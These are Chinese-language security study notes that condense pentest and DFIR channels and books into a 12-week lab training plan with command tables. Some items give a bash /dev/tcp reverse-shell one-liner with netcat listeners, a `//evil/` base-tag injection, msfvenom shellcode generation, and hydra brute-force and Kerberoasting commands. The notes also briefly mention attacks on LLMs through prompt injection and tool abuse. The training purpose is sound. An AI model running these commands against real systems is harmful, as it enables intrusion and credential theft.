# 12 研读纪要（安全侧）

用途：把 4 个高质量频道的方法论与 4 本专著的知识结构压缩成可执行条目，并指到本技能的具体文件，避免「看过但用不出来」。

## 0. 使用方式

1. 先按当前任务选频道（做取证→John Hammond/TCM 蓝队；做二进制→LiveOverflow；补基础→NetworkChuck）。
2. 只取表中 1-2 个主题，不要整季刷完；刷完记不住等于没看。
3. 打开对应 `references/NN` 文件，按该文件的判据动手。
4. 产出物必须落到磁盘（笔记/脚本/报告），没有文件就当没学。

判据：每次学习结束能回答「我新增了哪条可执行判据」，答不出就重看该段。

## 1. NetworkChuck：网络地基 + 入门攻击面

频道定位：把抽象网络概念变成可动手的 homelab 场景，适合做「基础补课 + 工具第一次上手」。

| # | 最有价值的主题 | 落地文件 | 一句可执行建议 |
|---|---|---|---|
| 1 | 网络基础：TCP 三次握手、DNS 递归、NAT、路由与子网 | `references/02` | 用 `tcpdump -i any -n 'tcp[tcpflags] & tcp-syn != 0'` 抓一次自己的握手，对着包讲一遍 |
| 2 | homelab 与网段隔离（攻击网/受害网/DMZ） | `references/02` | 先画出三张网段的 IP 表再动手，任何扫描前先确认自己在哪个段 |
| 3 | Kali 入门与工具选型（nmap/burp/hydra 各管一段） | `references/02`、`references/03` | 每个工具只记「输入什么、输出什么、判据是什么」三行 |
| 4 | OSINT：Sherlock 用户名横查、PhoneInfoga 号码画像 | `references/02` | `sherlock user1 --timeout 10 -o out.txt`，先跑 20 个站点足够，别一次全跑 |
| 5 | WiFi 三层（物理/链路/认证）与 WPA2 四次握手、hashcat 破解 | `references/05` | 抓一次 4-way handshake 转 hc22000，再用小字典跑一次，理解「握手完整性决定成败」 |

执行建议：把「反向 shell 与监听端」当独立技能练——`nc -lvnp 4444` 与目标侧一行回连，练到能盲打，这是后面所有利用链的收尾动作。

关键操作细节：

- homelab 用虚拟网卡分段（`192.168.56.0/24` 打靶、`10.0.0.0/24` 受害），先写 IP 表再开机。
- 抓包前先 `ip a` 确认接口名，Android 上是 `wlan0`，Kali 上是 `eth0`。
- DNS 排查固定三步：`dig +trace`、`dig @8.8.8.8`、对比本地 resolver，快速区分「解析错」还是「被劫持」。
- hashcat 只在自己抓的 handshake 上跑，字典先用 `rockyou` 前 10 万行做速度基线。
- 反向 shell 优先用 `bash -i >& /dev/tcp/ip/port 0>&1`，失败再换 `python3 -c`，最后才用 `nc -e`。

## 2. John Hammond：恶意软件分析与钓鱼实战

频道定位：以「拿到样本→拆开→讲清楚」为主线，最适合喂养 09 号文件的取证与检测能力。

| # | 最有价值的主题 | 落地文件 | 一句可执行建议 |
|---|---|---|---|
| 1 | Gootloader 投递链（SEO 诱饵 → ZIP/JS → 多级载荷） | `references/09` | 复现时只保留「文件落地→脚本执行→外联」三段，其余噪音剪掉 |
| 2 | Snip3 / Remcos 类 loader（.NET 混淆 + 反射加载） | `references/09` | 用 `dnSpy`/`de4dot` 先看字符串与入口，再决定是否动态跑 |
| 3 | KOVTER 与注册表驻留/无文件执行 | `references/09` | 在隔离机写注册表快照 diff，把「改了哪些键」变成检测规则 |
| 4 | VBScript/JScript 解码与手工去混淆（`eval` 链、`Chr()` 拼接） | `references/09` | 把 `eval` 换成 `WScript.Echo` 逐层打印，比任何工具都快 |
| 5 | 钓鱼基础设施与暗网情报、CTF/TryHackMe 训练法 | `references/03` | 每个样本产出一条 IOC + 一条 Sigma，才算分析完 |

执行建议：分析任何样本都先算哈希并写 `sample.json`（来源、哈希、家族猜测、关键行为三行），后面写报告直接引用。

关键操作细节：

- 解压一律在隔离虚拟机 + 断网快照，`7z x sample.zip -oout` 之后先看文件类型：`file out/*`。
- JS/VBS 先格式化再读（`js-beautify`），找 `eval`/`Execute`/`ActiveXObject` 三个关键字。
- .NET 样本用 `dnSpy` 打开看入口与字符串，先定位 C2 配置再谈行为。
- 动态跑之前先开 `procmon` 与 `fakenet-ng`，一次跑完拿到文件、注册表、网络三类证据。
- 每个样本写一条 YARA（字符串 3 个 + 条件），命中率当天验证。
- 钓鱼页面分析用 `wget -p -k` 存站，再看表单 `action` 与 JS 校验逻辑。

## 3. The Cyber Mentor（TCM Security）：完整渗透 + 蓝队 DFIR

频道定位：课程化、时长足、覆盖「红到蓝」的完整链路，是本技能 03/05/08/09 的主要骨架来源。

| # | 最有价值的主题 | 落地文件 | 一句可执行建议 |
|---|---|---|---|
| 1 | 12-15 小时完整渗透流程（外网→内网→域控→报告） | `references/03` | 按他的顺序走一遍并计时，找出自己最慢的一段单独练 |
| 2 | AD 攻防（枚举→Kerberoasting→ACL 滥用→域控） | `references/03`、`references/05` | 先在 lab 建 3 台机器的域，再练 `bloodhound-python` 采集 |
| 3 | 缓冲区溢出（fuzzing→offset→EIP→shellcode） | `references/08` | 用 vulnserver/oscp 风格靶机，把 offset 计算写成脚本复用 |
| 4 | OSINT 5 小时体系（域名→人员→凭据泄露） | `references/03` | 输出一张「资产-人员-泄露」三列表，作为钓鱼演练输入 |
| 5 | 蓝队 DFIR + PowerShell 狩猎 + 基线化 | `references/09` | 先用 `Get-WinEvent` 写三条狩猎查询，再谈 SIEM |
| 6 | Web 逻辑漏洞：mass assignment、base 标签注入 | `references/08` | 对每个注册/更新接口试一次多传 `role=admin` 类字段 |

执行建议：把「基线化」当日常——采集一次干净主机的进程/服务/计划任务快照，之后所有异常都靠 diff 找，比凭空狩猎快 10 倍。

关键操作细节：

- 完整渗透课按「外网→立足→提权→横向→域控→报告」六段计时，记录每段耗时。
- AD lab 最小可用：1 DC + 1 成员机 + 1 Kali，先跑 `bloodhound-python -c All` 出图。
- 缓冲区溢出固定五步：fuzz 崩溃 → `pattern_create` 找 offset → 控 EIP → 找 `jmp esp` → 放 shellcode。
- OSINT 5 小时体系输出「域名-子域-邮箱-泄露口令」四层，每层给置信度。
- PowerShell 狩猎三条起手：`Get-WinEvent -FilterHashtable @{LogName='Security';Id=4688}`、服务创建 7045、计划任务 106。
- mass assignment：对注册/资料更新接口多传 `is_admin`、`role`、`verified`，看响应是否变化。
- base 标签注入：测 `<base href="//evil/">` 能否劫持相对路径资源，配合 CSP 缺失才成立。

## 4. LiveOverflow：二进制与真实漏洞研究

频道定位：从 0 讲清二进制利用原理，再上升到真实 CVE 与厂商补丁分析，是 08 与逆向技能的理论源。

| # | 最有价值的主题 | 落地文件 | 一句可执行建议 |
|---|---|---|---|
| 1 | bin 0x00-0x0E 系列：栈布局、栈溢出、返回地址覆盖 | `references/08` | 每个视频配一个 pwntools 脚本，脚本能跑通才算学会 |
| 2 | shellcode 编写与 `execve("/bin/sh")` 手写 | `references/08` | 手写 23 字节 x86_64 shellcode 并用 `nasm` 汇编验证 |
| 3 | keygen 与 crackme 逆向（算法还原） | `references/08` | 用 radare2 的 `aaa; pdf @ main` 起手，先找比较指令 |
| 4 | 真实漏洞研究：WebP 解析、Zenbleed、Pwn2Own 思路 | `references/08` | 选一个 CVE 读补丁 diff，反推触发条件并写 PoC 骨架 |
| 5 | CTF 方法论与 LLM 攻防（提示注入、工具滥用） | `references/03`、`references/08` | 把提示注入当「输入验证漏洞」处理，测边界而非猜口令 |

执行建议：逆向时永远先回答「这个程序信任了哪个输入」，答案通常就是漏洞点，比逐行读汇编高效。

关键操作细节：

- 每集配一个 pwntools 脚本骨架：`cyclic` 定位 offset、`ELF` 找符号、`process` 起进程。
- 栈溢出先关保护理解原理（`-fno-stack-protector -z execstack`），再逐个开 CANARY/NX/PIE 练绕过。
- shellcode 用 `msfvenom -p linux/x64/exec CMD=/bin/sh -f python` 起步，再手写一遍理解字节。
- keygen 类 crackme 用「输入→变换→比较」三段切开，在比较指令下断点看期望值。
- 读真实 CVE 先读补丁 diff（边界检查、类型转换），再写触发条件，最后才谈利用。
- CTF 卡住 30 分钟就换题，赛后必须写 writeup，否则第二次还是不会。

## 5. 四本专著的结构化要点

### 5.1 《The Web Application Hacker's Handbook, 2e》(Wiley, 2011)

| # | 核心章节要点 | 用法 |
|---|---|---|
| 1 | 攻击面映射：枚举内容与功能（隐藏目录、参数、API） | 先做地图再做攻击，对应 `references/03` 的侦察段 |
| 2 | 客户端校验一律视作无效：绕过前端校验、改隐藏字段 | 任何「前端拦截」都当作不存在 |
| 3 | 认证攻击：用户名枚举、暴力、多阶段与「忘记密码」链 | 优先打重置流程，收益最高 |
| 4 | 会话管理缺陷：token 可预测、固定会话、跨域泄露 | 抓 20 个 token 看熵与规律 |
| 5 | 访问控制：水平越权（换 ID）、垂直越权（换角色） | 每个对象接口都换一次 ID 试 |
| 6 | 注入类：SQL、XXE、OS Command、XPath、LDAP | 用时间盲注做兜底验证 |
| 7 | 执行用户提交代码：XSS（反射/存储/DOM）、CSRF、HTTP 头注入 | 存储型优先打后台 |
| 8 | 逻辑缺陷：多步流程跳步、数量/价格篡改、竞态 | 对着业务流程画状态机再找缺口 |
| 9 | 共享主机与后端组件：虚拟主机枚举、缓存投毒 | 同 IP 反查其他站点 |
| 10 | 攻击数据存储与定制自动化：SQL 进阶、脚本化 fuzz | 把重复动作写成脚本，一次跑全站 |

结论：这本书的价值不在 payload，而在「映射→枚举→逐类验证」的方法论，任何 Web 项目都按这十类过一遍。

### 5.2 《Red Team Development and Operations》(Joe Vest & James Tubberville, 2020)

| # | 核心章节要点 | 用法 |
|---|---|---|
| 1 | 红队的定义与价值：模拟真实对手而非做渗透测试 | 目标写成「达成业务影响」而非「拿到 shell」 |
| 2 | 团队结构与角色：操作手、基础设施、情报、报告 | 小团队一人多角但要分离「执行」与「记录」 |
| 3 | 授权与交战规则（RoE）：范围、时间、禁区、中止条件 | RoE 先于一切工具，写清 IP/域名/账号池 |
| 4 | 目标设定与威胁模型：对齐真实 TTP | 用 ATT&CK 选 TTP，不用「工具清单」 |
| 5 | 基础设施与 OPSEC：重定向、域名分类、指纹规避 | 基础设施与操作手环境物理隔离 |
| 6 | 攻击生命周期：侦察→初始访问→持久化→提权→横向→目标 | 每阶段留证据与时间戳，供紫队复盘 |
| 7 | 工具与 C2 选择：商用/开源/自研的取舍 | 先定检测对抗需求，再选 C2 |
| 8 | 报告与交付：技术报告 + 管理层摘要 + 复现步骤 | 每条发现给「证据 + 影响 + 修复」三件套 |
| 9 | 度量与成熟度：覆盖率、达成率、被检出率 | 用 10 号文件的度量表落地 |
| 10 | 与蓝队协作：紫队化、实时旁听、规则共建 | 演练中就把缺口转成规则，别等报告 |

结论：红队的产出是「组织防御的改进」，不是「一张拿到域管的截图」。

### 5.3 《The Hacker Playbook 3》(Peter Kim, 2018)

| # | 核心章节要点 | 用法 |
|---|---|---|
| 1 | 前期准备与 OSINT：目标画像、泄露凭据、社交面 | 泄露口令优先试，命中率最高 |
| 2 | 钓鱼与载荷：宏、LNK、ISO/IMG 容器、HTML 走私 | 现代环境优先容器类投递 |
| 3 | 外部初始访问：暴露面服务、VPN、Citrix、Exchange | 先打边界设备（见 `references/06` 类边界条目） |
| 4 | Windows 提权：服务权限、令牌、UAC、内核 | 先跑 `winPEAS` 再决定路线 |
| 5 | Linux 提权：SUID、sudo 配置、cron、内核 | 对应 `references/05` 的提权清单 |
| 6 | 凭据窃取与域内侦察：LSASS、SAM、Kerberoast、ACL | 拿到一个域账号立刻做 BloodHound |
| 7 | 横向移动与持久化：PtH、WMI、WinRM、计划任务 | 每条横向路径都要能解释「为什么不被发现」 |
| 8 | C2 与免杀：分阶段载荷、睡眠、混淆 | 免杀是持续对抗，不是一次性配置 |
| 9 | 数据外带与影响证明：只取证明所需的最少数据 | 外带数据留哈希，原件删除 |
| 10 | 收尾：清理、报告、与防守方交接 | 清理清单逐项签字 |

结论：这本书是「操作手册」，适合当 checklist 用；每条技术都要回到 13 号文件映射到 technique，否则度量不出来。

### 5.4 《Blue Team Handbook: Incident Response Edition》(Don Murdoch, 2014)

| # | 核心章节要点 | 用法 |
|---|---|---|
| 1 | IR 生命周期与准备：预案、联系人、工具包 | 预案没演练过等于没有 |
| 2 | 网络基线：NetFlow、DNS、代理的正常态 | 先建基线，异常才有参照 |
| 3 | Windows 主机工件：Prefetch/注册表/日志/服务 | 对应 09 号文件第 2 节 |
| 4 | 日志与 SIEM：采集、归一化、关联规则 | 先保证「有日志」，再谈「有告警」 |
| 5 | 内存分析：进程、注入、网络连接 | 对应 09 号文件第 3 节 |
| 6 | 恶意软件三视角：静态、动态、行为 | 三视角结论不一致时以行为为准 |
| 7 | 时间线与证据：UTC、哈希、保管链 | 对应 09 号文件第 5、8 节 |
| 8 | 遏制与根除：隔离策略、凭据轮换、重建 vs 清理 | 能重建就不要清理 |
| 9 | 沟通与升级：谁决策、多久汇报一次 | 固定节奏汇报，避免指挥口信息真空 |
| 10 | 演练与度量：桌面推演、红蓝对抗、MTTD/MTTR | 用 10 号文件的指标闭环 |

结论：蓝队书的核心是「流程与证据」，工具只是实现；时间线做不出来，其他都是猜测。

### 5.5 四本书的定位对照

| 书 | 定位 | 什么时候翻 | 对应文件 |
|---|---|---|---|
| WAHH 2e | Web 方法论词典 | 做 Web 项目前的分类清单 | `references/03`、`references/08` |
| Red Team Development | 组织与流程 | 立项、写 RoE、做汇报 | `references/10`、`references/12` |
| Hacker Playbook 3 | 操作 checklist | 内网实战逐条对照 | `references/03`、`references/05` |
| Blue Team Handbook | 响应手册 | 事件中按阶段执行 | `references/09` |

判据：一张表能回答「我现在该翻哪本」，就算读通了；仍靠记忆找内容说明没做索引。

### 5.6 章节要点到命令的对照（按需查阅）

| 要点 | 直接可跑的命令 |
|---|---|
| 内容枚举（WAHH 第 4 章） | `ffuf -u https://t/FUZZ -w ~/SecLists/Discovery/Web-Content/raft-small-words.txt -mc all -fs 0` |
| 会话 token 熵 | `for i in $(seq 20); do curl -si https://t/login | grep -i set-cookie; done` |
| 水平越权 | `curl -H 'Cookie: sid=A' https://t/api/user/1002`（A 属于 1001） |
| 认证攻击（RTD 第 3 章） | `hydra -L users.txt -P pass.txt t http-post-form "/login:u=^USER^&p=^PASS^:F=invalid"` |
| 域内侦察（HP3 第 6 章） | `bloodhound-python -u user -p pass -d corp.local -ns 10.0.0.10 -c All` |
| Kerberoasting | `impacket-GetUserSPNs corp.local/user:pass -dc-ip 10.0.0.10 -request` |
| 主机工件（BTH 第 3 章） | `PECmd.exe -d C:\Windows\Prefetch --csv out` |
| 内存分析（BTH 第 5 章） | `vol -f mem.raw windows.malfind` |
| 时间线（BTH 第 7 章） | `log2timeline.py --storage-file c.plaso /evidence` |
| 演练度量（RTD 第 9 章） | 建 10 号文件的 `purple_exercise` 表并跑汇总 SQL |

## 6. 12 周训练路线

| 周 | 主题 | 练手靶场 | 产出物 |
|---|---|---|---|
| 1 | 网络基础与抓包（TCP/DNS/NAT） | 自建 homelab + `tcpdump` | 一份握手分析笔记 + 3 张网段图 |
| 2 | 侦察与 OSINT（子域、人员、泄露） | 自有域名 + Sherlock/PhoneInfoga | 资产-人员-泄露三列表 |
| 3 | 端口与服务识别（nmap 全流程） | HTB/TryHackMe 简单机 | 一份带判据的扫描报告 |
| 4 | Web 基础漏洞（OWASP Top 10 实操） | DVWA/juice-shop | 10 类漏洞各一条 PoC |
| 5 | Web 进阶（越权、逻辑、mass assignment） | 自建业务 mock | 越权矩阵表（角色×接口） |
| 6 | 口令攻击（hydra/john/hashcat） | 自建 SSH/Web 登录 | 字典策略与耗时对比表 |
| 7 | Linux 提权 | TryHackMe Linux 提权房 | 提权 checklist v1 |
| 8 | Windows 提权与凭据 | HTB Windows 简单机 | 提权路径图 + 凭据面清单 |
| 9 | AD 攻防（枚举→Kerberoast→横向） | 自建 3 机域 | BloodHound 图 + 攻击路径说明 |
| 10 | 二进制与逆向入门（栈溢出、crackme） | pwn.college / crackmes.one | 3 个 pwntools 脚本 |
| 11 | 蓝队取证（Windows 工件 + 内存） | 公开取证镜像 | 一份 4 小时时间线 |
| 12 | 紫队演练与报告（含 ATT&CK 映射） | 自己的 lab 全链 | 演练报告 + Navigator layer |

判据：每周产出物必须能被别人复现（有命令、有输入、有结果），否则该周视为未完成。

### 6.1 每周时间预算（按 10 小时/周）

| 分配 | 时长 | 内容 |
|---|---|---|
| 看/读 | 2h | 只取 1 个主题，做笔记摘 5 条判据 |
| 动手 | 5h | 靶场实操，必须跑通端到端 |
| 写产出 | 2h | 报告/脚本/checklist |
| 复盘 | 1h | 更新本技能对应文件的「常见坑」 |

### 6.2 靶场选择原则

- 前 4 周用固定靶场（DVWA、juice-shop、TryHackMe 引导房），减少环境折腾。
- 5-9 周用有评分机制的（HTB、VulnHub），逼自己在时限内完成。
- 10-12 周必须自建（域环境、取证镜像、演练场景），因为真实工作没有现成靶场。

判据：能自己搭出「域 + 受害机 + 攻击机 + 日志源」四件套，才算具备演练自持能力。

## 7. 频道与专著的互补关系

| 缺口 | 用频道补 | 用专著补 |
|---|---|---|
| 网络原理不牢 | NetworkChuck | — |
| 样本看不懂 | John Hammond | BTH 第 6 章 |
| 内网无从下手 | TCM AD 课 | Hacker Playbook 3 |
| 二进制恐惧 | LiveOverflow | — |
| Web 只会打点不会体系 | — | WAHH 2e |
| 报告写不出、汇报讲不清 | — | Red Team Development |
| 事件中乱了阵脚 | TCM 蓝队 DFIR | BTH |

判据：任一缺口都能指到「频道某主题」或「专著某章」，说明索引建成。

## 8. 研读笔记模板（每主题一份）

```markdown
# [主题] 笔记
- 来源：频道/书名 + 集数或章节
- 一句话结论：
- 可执行判据（3-5 条）：
  1.
  2.
- 命令/脚本（可直接复制）：
- 我踩的坑：
- 落到本技能哪个文件：references/NN
- 下次遇到什么场景会用到：
```

写完未填「命令」与「坑」两栏，视为无效笔记。

## 9. 12 周后的能力自评

| 能力 | 合格标准 | 自评 |
|---|---|---|
| 侦察 | 拿到域名 2 小时内出资产表 | ☐ |
| Web 验证 | 10 类漏洞各能独立验证并给判据 | ☐ |
| 口令 | 能选字典与工具并解释耗时差异 | ☐ |
| Linux 提权 | 拿到 shell 1 小时内找到 1 条提权路径 | ☐ |
| Windows/AD | 能画出一条到域控的完整路径 | ☐ |
| 二进制 | 能独立完成一个栈溢出并写脚本 | ☐ |
| 取证 | 4 小时内出首份时间线 | ☐ |
| 紫队 | 能设计并执行一轮 10 technique 演练 | ☐ |
| 报告 | 技术版与管理版各一份，30 分钟内可讲完 | ☐ |

九项中低于 6 项具备，不要接真实项目；先把自评表补到 7 项以上。

## 10. 频道内容取舍（避免时间黑洞）

| 内容类型 | 建议投入 | 理由 |
|---|---|---|
| 概念讲解（网络/协议） | 看 1 遍 + 手画 1 次 | 画不出来就是没懂 |
| 工具演示 | 只看命令结构，自己重打 | 照抄会忘，重打才记 |
| 样本分析长视频 | 只跟关键 3 段（落地/执行/外联） | 全跟耗时且细节过时 |
| CTF 通关视频 | 赛后再看，先自己卡 30 分钟 | 先看会形成假会 |
| 新闻/观点类 | 跳过或 2 倍速 | 不产生可执行判据 |

判据：一小时学习如果没产出一条判据或一段命令，这一小时记为「消费」而非「训练」，不计入 12 周进度。

## 常见坑

- 只看视频不动手，看完 4 个频道仍然不会做时间线；每看 1 小时必须产出 1 个可复现文件。
- 把频道里的工具名当方法：记住的是「用了 Cobalt Strike」，而不是「用了 T1055 进程注入」。
- OSINT 一次跑全量站点，被目标 WAF 封 IP，也把自己暴露在公开日志里。
- 学 AD 只在别人的靶场点下一步，不自己建域，遇到真实环境不会排错。
- 逆向一上手就逐行读汇编，忽略「输入信任边界」，效率极低。
- 读专著只摘结论不落地表格，三个月后全部忘光；每本书至少抄成一张可查表。
- 12 周计划排太满（每周两个主题），第 3 周就崩；宁可每周一个主题做透。
- 报告只写「已拿下」，不写「怎么被发现的」，红队价值丢一半。
- 把频道里的过期工具版本直接照抄，命令参数已变，报错后误判为环境问题。
- 笔记只抄结论不抄「怎么验证」，半年后复现不出自己的实验。
